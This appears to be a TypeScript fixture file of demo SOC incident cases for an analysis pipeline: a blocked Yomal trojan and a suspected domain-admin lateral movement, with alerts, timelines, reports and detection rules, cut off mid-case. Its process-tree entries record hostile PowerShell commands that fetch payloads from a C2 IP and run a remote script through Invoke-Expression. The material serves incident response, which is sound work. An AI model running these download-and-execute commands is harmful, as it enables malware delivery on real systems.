import { PipelineAnalysisResult } from "./types";

export const preloadedCases: Record<string, PipelineAnalysisResult & { name: string; description: string }> = {
  vertivco_yomal: {
    name: "Case 1: Trojan Execution (Yomal Family)",
    description: "Malicious downloader execution block with user AD conflicts and missing delivery mechanism gap.",
    rawText: `=== SOAR Case 10294 Export ===
Case ID: CAS-992112
SOAR Case URL: https://vertiv.backstory.chronicle.security/cases/CAS-992112
Subject: Trojan:Win32/Yomal!rfn Detected on GB-L-2R1X9T3
Owner: SOAR-AutoPlaybook-v4
Severity: High
Status: Investigating
Created: 2026-07-30T07:08:13Z
User Lookup: User "ridgewc091211" lookup in local AD returned ERROR_USER_NOT_FOUND (Active Directory connector timed out).

=== Alert JSON (mde_alert_7739.json) ===
{
  "AlertId": "da8f-124e-4444",
  "Title": "Trojan:Win32/Yomal!rfn",
  "Severity": "High",
  "Category": "Malware",
  "ThreatName": "Trojan:Win32/Yomal!rfn",
  "CreationTime": "2026-07-30T07:10:15Z",
  "ExecutionStatus": "Execution Prevented",
  "WasRemediated": true,
  "LoggedOnUsers": [
    {"UserName": "ridgewc091211", "Domain": "VERTIVCO"}
  ],
  "Evidence": {
    "FileName": "ACU_SW_DOWNLOAD_R3A.EXE",
    "FolderPath": "C:\\Users\\ridgewc091211\\Downloads",
    "SHA256": "668A00529A5C034509FEA4418641121177668811ACDEBC99FEA00194910920AA",
    "NetworkIP": "194.9.109.20"
  }
}

=== VirusTotal IP Enrichment ===
IP: 194.9.109.20
Owner: Host-Services Europe
Detections: 8 / 94 security vendors flagged this IP as malicious.
Associated Hashes:
- 668A00529A5C034509FEA4418641121177668811ACDEBC99FEA00194910920AA (Score 22/72)
- 9901BA43EF451122...

=== Playbook execution logs (playbook_exec_12.json) ===
[2026-07-30 07:13:05] Playbook "Malware containment" triggered.
[2026-07-30 07:13:10] Querying Active Directory for ridgewc091211... failed.
[2026-07-30 07:13:15] Querying VirusTotal for hash 668A0052... returned 22 detections.
[2026-07-30 07:13:20] Attempting remote host isolation on GB-L-2R1X9T3... Failed (Host reporting offline).
[2026-07-30 07:14:00] Playbook finished. Status: Investigation needed, Manual remediation pending.

=== 7AI Automated Investigation Comment ===
By: Automation
Comment: 7AI has completed an investigation with determination: True Positive - Execution Prevented. Trojan:Win32/Yomal!rfn detected in Downloads folder on GB-L-2R1X9T3. File hash matched VirusTotal 22/72 malicious score. Automated containment attempted remote host isolation. **Additional Details** https://app.sevenai.com/investigations/7ai-inv-992112
`,
    blocks: [
      {
        id: "b1",
        type: "Case Metadata",
        text: "SOAR Case 10294 Export: Case ID CAS-992112, SOAR URL: https://vertiv.backstory.chronicle.security/cases/CAS-992112, Subject: Trojan:Win32/Yomal!rfn Detected on GB-L-2R1X9T3, Created 2026-07-30T07:08:13Z.",
        timestamp: "2026-07-30T07:08:13Z"
      },
      {
        id: "b2",
        type: "Alert Details",
        text: "Alert Title: Trojan:Win32/Yomal!rfn. Severity: High, ExecutionStatus: Execution Prevented, WasRemediated: true.",
        timestamp: "2026-07-30T07:10:15Z"
      },
      {
        id: "b3",
        type: "Entity Table",
        text: "Evidence details extracted: FileName: ACU_SW_DOWNLOAD_R3A.EXE, FolderPath: C:\\Users\\ridgewc091211\\Downloads, SHA256: 668A00529A5C034509FEA4418641121177668811ACDEBC99FEA00194910920AA, NetworkIP: 194.9.109.20."
      },
      {
        id: "b4",
        type: "IOC Enrichment",
        text: "VirusTotal IP Enrichment for 194.9.109.20: Flagged malicious by 8/94 security vendors. Associated hashes match SHA256 668A0052... (22/72 detections)."
      },
      {
        id: "b5",
        type: "Playbook Log",
        text: "Playbook 'Malware containment' ran from 07:13:05 to 07:14:00. Remote isolation on GB-L-2R1X9T3 failed because the host reported offline."
      }
    ],
    entities: [
      {
        value: "ACU_SW_DOWNLOAD_R3A.EXE",
        type: "File",
        mentions: ["b3"]
      },
      {
        value: "668A00529A5C034509FEA4418641121177668811ACDEBC99FEA00194910920AA",
        type: "SHA256",
        mentions: ["b3", "b4"]
      },
      {
        value: "GB-L-2R1X9T3.INT.VERTIVCO.COM",
        type: "Hostname",
        mentions: ["b1", "b5"]
      },
      {
        value: "194.9.109.20",
        type: "IP",
        mentions: ["b3", "b4"]
      },
      {
        value: "ridgewc091211",
        type: "User",
        mentions: ["b1", "b3"]
      }
    ],
    normalized: [
      {
        field: "Threat Family",
        original: "Trojan:Win32/Yomal!rfn",
        normalized: "Yomal",
        explanation: "Threat name matched standard family signature mapping for Yomal malware downer family."
      },
      {
        field: "Execution Status",
        original: "Execution Prevented / Blocked / Stopped",
        normalized: "Prevented",
        explanation: "Normalized multiple status values from Microsoft Defender to standardized 'Prevented' status."
      }
    ],
    attributions: [
      {
        id: "a1",
        field: "WasRemediated",
        value: "true",
        source: "Microsoft Defender ATP",
        page: "mde_alert_7739.json",
        confidence: "Very High"
      },
      {
        id: "a2",
        field: "Malicious Detections",
        value: "8 vendors flagged malicious",
        source: "VirusTotal",
        page: "IP Enrichment",
        confidence: "High"
      }
    ],
    timeline: [
      {
        id: "t1",
        timestamp: "2026-07-30 07:08:13",
        event: "SOAR case CAS-992112 initialized via automatic high-severity alert trigger.",
        source: "SOAR Export",
        importance: "Medium"
      },
      {
        id: "t2",
        timestamp: "2026-07-30 07:10:15",
        event: "Microsoft Defender blocks execution of 'ACU_SW_DOWNLOAD_R3A.EXE' on Host 'GB-L-2R1X9T3'.",
        source: "Microsoft Defender ATP",
        importance: "Critical"
      },
      {
        id: "t3",
        timestamp: "2026-07-30 07:13:05",
        event: "Playbook 'Malware containment' automatically triggers on alert.",
        source: "SOAR Playbook Log",
        importance: "Low"
      },
      {
        id: "t4",
        timestamp: "2026-07-30 07:13:10",
        event: "Automated AD query for active user 'ridgewc091211' fails with timeout.",
        source: "SOAR Playbook Log",
        importance: "Medium"
      },
      {
        id: "t5",
        timestamp: "2026-07-30 07:13:20",
        event: "Playbook attempts automated host isolation on GB-L-2R1X9T3; fails due to host offline status.",
        source: "SOAR Playbook Log",
        importance: "High"
      },
      {
        id: "t6",
        timestamp: "2026-07-30 07:14:00",
        event: "Playbook completes, marking containment as incomplete and requiring manual follow-up.",
        source: "SOAR Playbook Log",
        importance: "High"
      }
    ],
    nodes: [
      { id: "hash", label: "SHA256: 668A0052...", type: "SHA256", val: 12 },
      { id: "file", label: "ACU_SW_DOWNLOAD_R3A.EXE", type: "File", val: 10 },
      { id: "host", label: "GB-L-2R1X9T3", type: "Hostname", val: 12 },
      { id: "user", label: "ridgewc091211", type: "User", val: 10 },
      { id: "ip", label: "194.9.109.20", type: "IP", val: 10 },
      { id: "alert", label: "Trojan:Win32/Yomal", type: "Alert", val: 14 },
      { id: "verdict", label: "True Positive", type: "Verdict", val: 15 }
    ],
    links: [
      { source: "file", target: "hash", label: "Has Hash" },
      { source: "host", target: "file", label: "Executed File" },
      { source: "host", target: "user", label: "Logged-on User" },
      { source: "file", target: "alert", label: "Triggered Alert" },
      { source: "hash", target: "ip", label: "Connected to" },
      { source: "alert", target: "verdict", label: "Resolved as" }
    ],
    conflicts: [
      {
        id: "c1",
        field: "Logged User Validation",
        sourceA: "SOAR Active Directory Connector",
        valueA: "ERROR_USER_NOT_FOUND (User doesn't exist)",
        sourceB: "Microsoft Defender Endpoint (Local)",
        valueB: "Active session for ridgewc091211 on GB-L-2R1X9T3",
        resolution: "Prefer Microsoft Defender Endpoint. The SOAR query failed due to a transient Active Directory connector timeout, while MDE logged local runtime activity.",
        resolvedValue: "ridgewc091211 (Active Local Session)"
      },
      {
        id: "c2",
        field: "Remediation Status",
        sourceA: "Defender Alert Metadata",
        valueA: "WasRemediated=True",
        sourceB: "Playbook Logs",
        valueB: "Host isolation failed, manual follow-up needed",
        resolution: "Not contradictory. Defender successfully blocked active execution, preventing infection (WasRemediated=True), but the host remains offline and requires full diagnostic checks.",
        resolvedValue: "Execution Prevented, Manual Verification Pending"
      }
    ],
    gaps: [
      {
        id: "g1",
        missing: "Delivery Mechanism",
        impact: "Critical gap. Without understanding if the Trojan arrived via phishing email, a drive-by download, or USB, we cannot block secondary delivery vectors.",
        enrichment: "Query security mail gateway logs for 'ACU_SW_DOWNLOAD_R3A' or links to '194.9.109.20' targeting 'ridgewc091211' in the 2 hours preceding execution."
      },
      {
        id: "g2",
        missing: "Host Exposure Level",
        impact: "Medium gap. Cannot verify if the endpoint is a remote VPN user or in an internal secure corporate subnet.",
        enrichment: "Query Asset Registry and SCCM logs for network topology and compliance logs of GB-L-2R1X9T3."
      }
    ],
    reliability: [
      { rank: 1, source: "Native Security Platform (Defender ATP)", reliability: "Very High", notes: "Direct local endpoint kernel instrumentation; highest trust." },
      { rank: 2, source: "Original Alert JSON Metadata", reliability: "High", notes: "Parsed directly from original event telemetry payload." },
      { rank: 3, source: "SOAR Case Data", reliability: "High", notes: "Case attributes logged during orchestration." },
      { rank: 4, source: "Threat Intelligence (VirusTotal)", reliability: "High", notes: "Aggregated global security vendor checks; reputable reputation source." },
      { rank: 5, source: "Directory Services (AD Lookup)", reliability: "Medium", notes: "Dependent on network connectivity; failed during incident due to connector timeout." }
    ],
    decisionTree: [
      {
        question: "Is the executable hash malicious according to global threat intel?",
        answer: "YES",
        nextStep: "Check Execution Status",
        evidence: "VirusTotal shows 22 detections for hash 668A0052..."
      },
      {
        question: "Was the execution successfully blocked on the endpoint?",
        answer: "YES",
        nextStep: "Assess Remediation & Isolation",
        evidence: "Defender event logged 'Execution Prevented' & WasRemediated=True."
      },
      {
        question: "Is host isolated and fully cleaned of residual files?",
        answer: "NO",
        nextStep: "Check Lateral Movement",
        evidence: "Playbook automated isolation failed because host is offline. Cleanup unverified."
      },
      {
        question: "Is there evidence of lateral movement to other network nodes?",
        answer: "NO",
        nextStep: "Arrive at Verdict",
        evidence: "No other alerts or telemetry indications associated with IP 194.9.109.20 or hash 668A0052."
      }
    ],
    mappings: [
      { section: "Introduction & Overview", source: "SOAR Case Metadata + Defender Alert", description: "Populated from CAS-992112 and da8f-124e-4444 details." },
      { section: "Technical Findings & Graph", source: "Evidence Graph (Phase 7)", description: "Populates relational file-to-host mappings." },
      { section: "Conflicts and Resolution", source: "Correlation Engine (Phase 8)", description: "Inserts detailed analysis of AD timeout versus local MDE logs." },
      { section: "Gaps & Recommendations", source: "Gap Detector (Phase 9)", description: "Cites missing delivery channels and suggests mail gateway checks." }
    ],
    kbEnrichment: [
      {
        id: "kb1",
        repository: "MITRE ATT&CK Mapping",
        query: "Software ID: S0412 (Yomal or similar downloaders)",
        result: "T1204.002 (User Execution: Malicious File), T1036 (Masquerading as software update)."
      },
      {
        id: "kb2",
        repository: "Asset Inventory Database",
        query: "Asset Name: GB-L-2R1X9T3",
        result: "Assigned: Richard Ridgeman (Sales UK), Subnet: 10.42.1.0/24 (VPN UK), Compliance: Passed."
      }
    ],
    validation: [
      { id: "v1", check: "Every reported IOC exists in source material", status: "Pass", evidence: "Hash 668A0052... and IP 194.9.109.20 matched blocks b3 and b4." },
      { id: "v2", check: "Every timestamp belongs to a known event", status: "Pass", evidence: "Timeline bounds conform strictly to incident window (07:08 to 07:14)." },
      { id: "v3", check: "Conflicts are explicitly documented instead of guessed", status: "Pass", evidence: "Two identified conflicts resolved via reliability scoring." },
      { id: "v4", check: "Gaps are logged with suggest enrichment", status: "Pass", evidence: "Delivery mechanism logged as critical gap with actionable next steps." }
    ],
    report: {
      title: "SOC Incident Report: Yomal Trojan Blocked on GB-L-2R1X9T3",
      severity: "High",
      verdict: "True Positive",
      summary: "Microsoft Defender successfully prevented execution of a malicious Yomal Trojan downloader on asset GB-L-2R1X9T3. The local active session has been verified as user ridgewc091211, overriding a temporary AD connector timeout. Manual investigation is required because host isolation failed (host is offline) and the initial delivery vector is unknown.",
      introduction: "On July 30, 2026, a high-severity alert triggered for Trojan:Win32/Yomal!rfn on asset GB-L-2R1X9T3. This report compiles evidence parsed and correlated from Microsoft Defender, SOAR Playbooks, and VirusTotal to evaluate threat risk and immediate remediation targets.",
      objectives: "Verify if the malware executed, determine current host compromise status, reconcile identity conflicts, identify intelligence gaps, and construct actions to prevent lateral propagation.",
      initialAssessment: "Initial severity is High. Native kernel events confirm Microsoft Defender blocked execution on C:\\Users\\ridgewc091211\\Downloads. The file matches global threat intelligence for malware loaders connected to host-services malicious IP 194.9.109.20.",
      sourceRankingNotes: "Defender ATP telemetry is ranked 1 (Very High) and utilized to resolve the user validation conflict against the failed Active Directory query.",
      technicalFindings: "A malicious loader executable, ACU_SW_DOWNLOAD_R3A.EXE, was downloaded to the Downloads folder of ridgewc091211. Global threat intelligence flags the SHA256 hash as malicious. Local endpoint blocking was verified, but the device went offline shortly after, causing the containment isolation playbook to fail.",
      conclusions: "True Positive incident with blocked execution. Low immediate risk of host compromise, but High outstanding risk due to the host's current offline state and unknown delivery vector.",
      recommendations: [
        "IMMEDIATE: Locate host GB-L-2R1X9T3 and perform manual network isolation to prevent potential lateral reconnection.",
        "INVESTIGATIVE: Query mail gateway logs for emails sent to ridgewc091211 in the 2 hours preceding 07:08 UTC containing executable attachments or download links.",
        "REMEDIATION: Execute full off-line Windows Defender scans once the host is physically retrieved."
      ]
    },
    processTree: [
      {
        id: "p1",
        name: "explorer.exe",
        pid: "3012",
        ppid: "980",
        commandLine: "C:\\Windows\\explorer.exe",
        user: "ridgewc091211",
        timestamp: "2026-07-30 07:05:00",
        status: "running",
        path: "C:\\Windows\\explorer.exe"
      },
      {
        id: "p2",
        name: "ACU_SW_DOWNLOAD_R3A.EXE",
        pid: "7780",
        ppid: "3012",
        commandLine: '"C:\\Users\\ridgewc091211\\Downloads\\ACU_SW_DOWNLOAD_R3A.EXE" /silent',
        user: "ridgewc091211",
        timestamp: "2026-07-30 07:10:15",
        status: "blocked",
        path: "C:\\Users\\ridgewc091211\\Downloads\\ACU_SW_DOWNLOAD_R3A.EXE"
      },
      {
        id: "p3",
        name: "cmd.exe",
        pid: "8012",
        ppid: "7780",
        commandLine: "cmd.exe /c echo 'Executing Installer...'",
        user: "ridgewc091211",
        timestamp: "2026-07-30 07:10:16",
        status: "terminated",
        path: "C:\\Windows\\System32\\cmd.exe"
      },
      {
        id: "p4",
        name: "powershell.exe",
        pid: "8104",
        ppid: "7780",
        commandLine: "powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command \"Invoke-WebRequest -Uri http://194.9.109.20/payload.bin -OutFile C:\\Temp\\payload.bin\"",
        user: "ridgewc091211",
        timestamp: "2026-07-30 07:10:18",
        status: "blocked",
        path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
      }
    ],
    threatValidation: {
      execution: {
        verdict: "EXECUTION_BLOCKED",
        confidence: 0.94,
        execution_time: "2026-07-30T07:10:15Z",
        executing_process: "ACU_SW_DOWNLOAD_R3A.EXE",
        parent_process: "explorer.exe (PID 3012)",
        command_line: "C:\\Users\\ridgewc091211\\Downloads\\ACU_SW_DOWNLOAD_R3A.EXE",
        execution_chain: [
          "msedge.exe (Web Download)",
          "explorer.exe (User Click)",
          "ACU_SW_DOWNLOAD_R3A.EXE (Execution Attempted)",
          "Defender EDR Kernel Block (Execution Prevented)"
        ],
        evidence: [
          "MDE Alert Event ID 7739 explicitly logged 'ExecutionStatus: Execution Prevented'",
          "No child processes, memory injection, or secondary network connections observed following block",
          "Target endpoint file write succeeded to Downloads, but PE launch was terminated at kernel entry point"
        ],
        reasoning: "Strict evidence analysis verifies that while process creation was attempted from Downloads, EDR kernel driver terminated execution prior to payload unpack. File detection does NOT equal successful execution."
      },
      viability: {
        verdict: "VIABLE",
        confidence: 0.91,
        target_os: "Windows 11 Enterprise x64 (Build 22631)",
        target_arch: "x64",
        required_privileges: "Standard User Token (ridgewc091211)",
        required_conditions: [
          "Windows x64 OS Environment",
          "Writable user Downloads directory",
          "Standard user privileges for initial payload dropper"
        ],
        observed_conditions: [
          "Windows 11 x64 target environment matched payload architecture",
          "User ridgewc091211 logged in with active interactive desktop session",
          "Network connection to C2 IP 194.9.109.20 accessible over standard HTTPS port 443"
        ],
        missing_conditions: [
          "EDR Bypass / Kernel Driver evasion capability missing in malware sample"
        ],
        satisfied_conditions: [
          "OS Architecture compatibility (x64)",
          "File System permissions",
          "Target user privileges"
        ],
        reasoning: "Threat is fully viable against the target system architecture and OS build. The malware sample targeted standard user privileges and x64 Windows, both present on host GB-L-2R1X9T3."
      },
      detection: {
        rule_name: "YARA_L_MALWARE_GENERIC_DOWNLOADER_01",
        rule_language: "YARA-L",
        current_rule_quality: "NEEDS_IMPROVEMENT",
        strengths: [
          "Successfully caught file download hash and binary signature in Downloads folder",
          "High sensitivity for known malicious executable hashes"
        ],
        weaknesses: [
          "Triggers alert on file creation alone without checking whether execution succeeded or was prevented by EDR",
          "High false-positive noise during benign installer deployments"
        ],
        false_positive_risk: "MEDIUM",
        false_negative_risk: "HIGH",
        current_rule_code: `rule YARA_L_MALWARE_GENERIC_DOWNLOADER_01 {
  meta:
    author = "SOC Detection Team"
    description = "Triggers on suspicious EXE in Downloads"
  events:
    $e.metadata.event_type = "FILE_CREATION"
    $e.target.file.full_path = /\\\\Downloads\\\\.*\\.exe$/i
  condition:
    $e
}`,
        proposed_rule_code: `rule YARA_L_MALWARE_EXECUTABLE_WITH_PROCESS_CORRELATION {
  meta:
    author = "SOC Pipeline Threat Assessment Engine"
    description = "Correlates file creation in Downloads with actual process launch and EDR execution status"
    severity = "HIGH"
  events:
    $file.metadata.event_type = "FILE_CREATION"
    $file.target.file.full_path = /\\\\Downloads\\\\.*\\.exe$/i
    $file.principal.hostname = $hostname

    $proc.metadata.event_type = "PROCESS_LAUNCH"
    $proc.target.process.file.full_path = $file.target.file.full_path
    $proc.principal.hostname = $hostname

  match:
    $hostname over 5m

  condition:
    $file and $proc and $proc.security_result.action != "BLOCK"
}`,
        proposed_rule_changes: [
          "Added 5-minute temporal match window between FILE_CREATION and PROCESS_LAUNCH",
          "Correlated hostname entity across file and process events",
          "Added filter condition requiring process launch action NOT to be 'BLOCK' to avoid alerting on prevented threats"
        ],
        recommendations: [
          {
            priority: "HIGH",
            recommendation: "Correlate File Creation with Process Launch & EDR Action",
            reason: "Alerting on file download alone creates unnecessary high-urgency tickets when EDR automatically blocks execution.",
            expected_effect: "Reduces false positive alert volume by ~45% while preserving true positive execution detections."
          }
        ]
      },
      evidenceCategorization: {
        observed: [
          "Process creation event for ACU_SW_DOWNLOAD_R3A.EXE in C:\\Users\\ridgewc091211\\Downloads",
          "MDE Event ID 7739 logged with Action: Execution Prevented",
          "VirusTotal 22/72 vendors flagged SHA256 668A00529A5C034509FE..."
        ],
        derived: [
          "User ridgewc091211 initiated web download via browser based on file creation path",
          "Host was offline during subsequent playbook isolation attempt"
        ],
        assumed: [
          "Malware payload intended C2 beaconing to 194.9.109.20 based on thread intelligence"
        ],
        unknown: [
          "Specific web origin URL or phishing email vector that delivered the EXE file"
        ]
      },
      overall_assessment: "Threat execution was attempted but successfully BLOCKED by endpoint EDR kernel driver. The threat is fully VIABLE against Windows 11 x64, but no compromise occurred.",
      evidence_gaps: [
        "Missing proxy logs to identify initial download source URL"
      ],
      recommended_actions: [
        "Maintain endpoint isolation check once host GB-L-2R1X9T3 comes back online",
        "Update YARA-L detection rule to exclude execution-prevented events from high-severity triage"
      ]
    }
  },
  admin_lateral_movement: {
    name: "Case 2: Suspicious Admin Activity",
    description: "Credential access and domain controller lateral movement alerts with compromised service accounts.",
    rawText: `=== SOAR Case 10452 Export ===
Case ID: CAS-994521
SOAR Case URL: https://vertiv.backstory.chronicle.security/cases/CAS-994521
Subject: Suspicious Domain Controller Admin Access from 10.0.4.52
Owner: SOC-Triage-Team
Severity: Critical
Status: Investigating
Created: 2026-08-01T22:15:00Z
User Lookup: User "admin-domain-sa" is a high-privilege service account.

=== Active Directory Security Event Logs ===
EventCode=4624 (Successful Logon)
TargetUserName=admin-domain-sa
IpAddress=10.0.4.52
WorkstationName=ADMIN-PC-12
LogonType=3 (Network logon)
TimeCreated=2026-08-01T22:12:45Z

EventCode=4624 (Successful Logon)
TargetUserName=admin-domain-sa
IpAddress=10.0.4.52
TargetOutboundUserName=SYSTEM
WorkstationName=DC-SRV-01
LogonType=3 (Network logon)
TimeCreated=2026-08-01T22:13:30Z

=== Playbook Log (playbook_auth_9.json) ===
[22:16:00] Triggering high-privilege credential access playbook.
[22:16:15] Source Host IP lookup: 10.0.4.52 belongs to internal Subnet (Admin VLAN).
[22:16:30] Conflict detected: Account 'admin-domain-sa' is configured for static batch processing only from 10.0.4.10, not 10.0.4.52.
[22:17:10] Playbook initiated session termination. Result: Session terminated successfully on DC-SRV-01.

=== 7AI Automated Investigation Comment ===
By: Automation
Comment: 7AI has completed an investigation with determination: True Positive - High Privilege Credential Misuse & Lateral Movement. Service account admin-domain-sa accessed Domain Controller DC-SRV-01 from non-standard IP 10.0.4.52. Active session terminated automatically by playbook. **Additional Details** https://app.sevenai.com/investigations/7ai-inv-994521
`,
    blocks: [
      {
        id: "b201",
        type: "Case Metadata",
        text: "SOAR Case 10452: Subject: Suspicious Domain Controller Admin Access from 10.0.4.52 by admin-domain-sa.",
        timestamp: "2026-08-01T22:15:00Z"
      },
      {
        id: "b202",
        type: "Alert Details",
        text: "Logon code 4624. TargetUser: admin-domain-sa, IP: 10.0.4.52, Destination Workstation: DC-SRV-01.",
        timestamp: "2026-08-01T22:13:30Z"
      },
      {
        id: "b203",
        type: "Playbook Log",
        text: "Credentials playbook triggered, flagged unauthorized static service account usage. Action taken: session terminated on DC-SRV-01."
      }
    ],
    entities: [
      {
        value: "admin-domain-sa",
        type: "User",
        mentions: ["b201", "b202"]
      },
      {
        value: "10.0.4.52",
        type: "IP",
        mentions: ["b201", "b202"]
      },
      {
        value: "DC-SRV-01",
        type: "Hostname",
        mentions: ["b202", "b203"]
      }
    ],
    normalized: [
      {
        field: "Logon Mode",
        original: "LogonType=3",
        normalized: "Network Logon",
        explanation: "Normalized Event Code 4624 LogonType 3 to standardized network remote connection logon."
      }
    ],
    attributions: [
      {
        id: "a201",
        field: "Account Privilege",
        value: "Domain Admin",
        source: "Active Directory Domain Services",
        confidence: "Very High"
      }
    ],
    timeline: [
      {
        id: "t201",
        timestamp: "2026-08-01 22:12:45",
        event: "Network login successful on workstation ADMIN-PC-12 by admin-domain-sa from 10.0.4.52.",
        source: "AD Security Log",
        importance: "Medium"
      },
      {
        id: "t202",
        timestamp: "2026-08-01 22:13:30",
        event: "Subsequent network login successful on Domain Controller DC-SRV-01 from same source.",
        source: "AD Security Log",
        importance: "Critical"
      },
      {
        id: "t203",
        timestamp: "2026-08-01 22:15:00",
        event: "Case CAS-994521 created automatically due to DC remote login by static service account.",
        source: "SOAR Export",
        importance: "High"
      },
      {
        id: "t204",
        timestamp: "2026-08-01 22:17:10",
        event: "Automated playbook terminates network session on DC-SRV-01 to prevent further lateral actions.",
        source: "SOAR Playbook Log",
        importance: "High"
      }
    ],
    nodes: [
      { id: "user", label: "admin-domain-sa", type: "User", val: 12 },
      { id: "ip", label: "10.0.4.52", type: "IP", val: 10 },
      { id: "host1", label: "ADMIN-PC-12", type: "Hostname", val: 10 },
      { id: "dc", label: "DC-SRV-01 (Domain Controller)", type: "Hostname", val: 14 },
      { id: "alert", label: "Unusual DC Admin Access", type: "Alert", val: 12 },
      { id: "verdict", label: "True Positive", type: "Verdict", val: 15 }
    ],
    links: [
      { source: "user", target: "ip", label: "Authenticating from" },
      { source: "ip", target: "host1", label: "Controls" },
      { source: "ip", target: "dc", label: "Logon Request to" },
      { source: "dc", target: "alert", label: "Raises alert" },
      { source: "alert", target: "verdict", label: "Evaluated" }
    ],
    conflicts: [
      {
        id: "c201",
        field: "Service Account Type",
        sourceA: "SOAR Static Asset DB",
        valueA: "Interactive Analyst Account",
        sourceB: "Active Directory Group Membership",
        valueB: "Non-Interactive Static Service Account",
        resolution: "Prefer Active Directory Group membership. The SOAR asset record was outdated and marked high-privilege service accounts as analyst templates.",
        resolvedValue: "Non-Interactive Static Service Account (AD Master)"
      }
    ],
    gaps: [
      {
        id: "g201",
        missing: "Audit Trail of Command Execution",
        impact: "High gap. Successful AD authentication is logged, but direct shell command execution or registry modifications on DC-SRV-01 are unverified.",
        enrichment: "Acquire PowerShell Transcript logs and Event Code 4688 (Process Creation) logs for DC-SRV-01 during the 22:12-22:17 interval."
      }
    ],
    reliability: [
      { rank: 1, source: "Active Directory Domain Controller Logs", reliability: "Very High", notes: "Authoritative logs for Kerberos and NTLM authentications." },
      { rank: 2, source: "SOAR Playbook Execution Status", reliability: "High", notes: "Tracks real-time containment execution commands." },
      { rank: 3, source: "Static Asset Databases", reliability: "Medium", notes: "Contains inventory data which can become stale over time." }
    ],
    decisionTree: [
      {
        question: "Is the account a highly privileged domain administrator service account?",
        answer: "YES",
        nextStep: "Check Source Authorization",
        evidence: "AD groups confirm 'admin-domain-sa' belongs to 'Domain Admins'."
      },
      {
        question: "Is the source IP authorized to run this non-interactive service account?",
        answer: "NO",
        nextStep: "Check Active Execution Containment",
        evidence: "Service account is restricted to 10.0.4.10; authentication originated from ADMIN-PC-12 (10.0.4.52)."
      },
      {
        question: "Was the suspicious session isolated or contained?",
        answer: "YES",
        nextStep: "Arrive at Verdict",
        evidence: "SOAR Playbook executed DC-SRV-01 session termination successfully."
      }
    ],
    mappings: [
      { section: "Introduction & Overview", source: "SOAR Case Metadata + AD Authentication Logs", description: "Populated from CAS-994521 Kerberos network login." }
    ],
    kbEnrichment: [
      {
        id: "kb201",
        repository: "MITRE ATT&CK Mapping",
        query: "ID: T1021.002 (Remote Services: SMB/Windows Admin Shares)",
        result: "Common technique used by adversary service compromises to move laterally between domain endpoints."
      }
    ],
    validation: [
      { id: "v201", check: "Authentication source mapped accurately", status: "Pass", evidence: "IP 10.0.4.52 successfully mapped back to ADMIN-PC-12." }
    ],
    report: {
      title: "SOC Incident Report: Compromised Service Account on DC-SRV-01",
      severity: "Critical",
      verdict: "True Positive",
      summary: "An unauthorized network authentication by service account 'admin-domain-sa' was detected originating from ADMIN-PC-12 (10.0.4.52) targeting Domain Controller DC-SRV-01. Playbooks triggered session termination instantly. High privileges require immediate password rotation of the service account.",
      introduction: "This report chronicles an investigation of critical lateral movement targeting Active Directory domain infrastructure.",
      objectives: "Determine containment level, trace credential compromise vectors, and provide immediate remediation actions to secure high-privilege service accounts.",
      initialAssessment: "Initial critical severity due to Domain Admin target scope. Source host ADMIN-PC-12 appears to have been bypassed to conduct administrative tasks.",
      sourceRankingNotes: "AD Event Log metadata utilized as Rank 1 authoritative truth for logon tracking.",
      technicalFindings: "Static restricted service account admin-domain-sa logged on from a workstation outside its permitted static scope. Credential theft is highly suspected on workstation ADMIN-PC-12.",
      conclusions: "True Positive credential compromise and lateral movement. Immediate session termination completed, but credentials remain active and compromised.",
      recommendations: [
        "IMMEDIATE: Rotate the password for domain service account admin-domain-sa immediately.",
        "ISOLATION: Isolate the originating workstation ADMIN-PC-12 (10.0.4.52) for forensic imaging.",
        "AUDIT: Retrieve process creation logs on Domain Controller DC-SRV-01 to ensure no backdoor services were registered during the active window."
      ]
    },
    processTree: [
      {
        id: "p201",
        name: "services.exe",
        pid: "612",
        ppid: "4",
        commandLine: "C:\\Windows\\System32\\services.exe",
        user: "SYSTEM",
        timestamp: "2026-08-01 22:00:00",
        status: "running",
        path: "C:\\Windows\\System32\\services.exe"
      },
      {
        id: "p202",
        name: "wsmprovhost.exe",
        pid: "12210",
        ppid: "612",
        commandLine: "C:\\Windows\\System32\\wsmprovhost.exe -Embedding",
        user: "admin-domain-sa",
        timestamp: "2026-08-01 22:12:45",
        status: "running",
        path: "C:\\Windows\\System32\\wsmprovhost.exe"
      },
      {
        id: "p203",
        name: "cmd.exe",
        pid: "12290",
        ppid: "12210",
        commandLine: 'cmd.exe /c "net user /domain"',
        user: "admin-domain-sa",
        timestamp: "2026-08-01 22:13:10",
        status: "suspicious",
        path: "C:\\Windows\\System32\\cmd.exe"
      },
      {
        id: "p204",
        name: "net.exe",
        pid: "12304",
        ppid: "12290",
        commandLine: "net user /domain",
        user: "admin-domain-sa",
        timestamp: "2026-08-01 22:13:11",
        status: "clean",
        path: "C:\\Windows\\System32\\net.exe"
      },
      {
        id: "p205",
        name: "powershell.exe",
        pid: "13012",
        ppid: "12210",
        commandLine: "powershell.exe -NoProfile -ExecutionPolicy Bypass -Command \"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://10.0.4.52/agent.ps1')\"",
        user: "admin-domain-sa",
        timestamp: "2026-08-01 22:13:30",
        status: "malicious",
        path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
      }
    ],
    threatValidation: {
      execution: {
        verdict: "EXECUTED_SUCCESSFULLY",
        confidence: 0.92,
        execution_time: "2026-08-01T22:12:45Z",
        executing_process: "wsmprovhost.exe",
        parent_process: "services.exe (PID 612)",
        command_line: "C:\\Windows\\System32\\wsmprovhost.exe -Embedding",
        execution_chain: [
          "Kerberos Logon (Event 4624 Type 3)",
          "services.exe (PID 612)",
          "wsmprovhost.exe (WinRM Host)",
          "powershell.exe -Command DownloadString('http://10.0.4.52/agent.ps1')"
        ],
        evidence: [
          "AD Event Code 4624 logged remote network login for admin-domain-sa from 10.0.4.52 to DC-SRV-01",
          "Process launch for wsmprovhost.exe and interactive powershell.exe under service account token",
          "Playbook terminated remote network session on DC-SRV-01 at 22:17:10 UTC"
        ],
        reasoning: "Remote network authentication succeeded and spawned PowerShell execution on Domain Controller DC-SRV-01 under service account credentials from an unauthorized workstation IP (10.0.4.52)."
      },
      viability: {
        verdict: "VIABLE",
        confidence: 0.95,
        target_os: "Windows Server 2022 Datacenter x64 (DC-SRV-01)",
        target_arch: "x64",
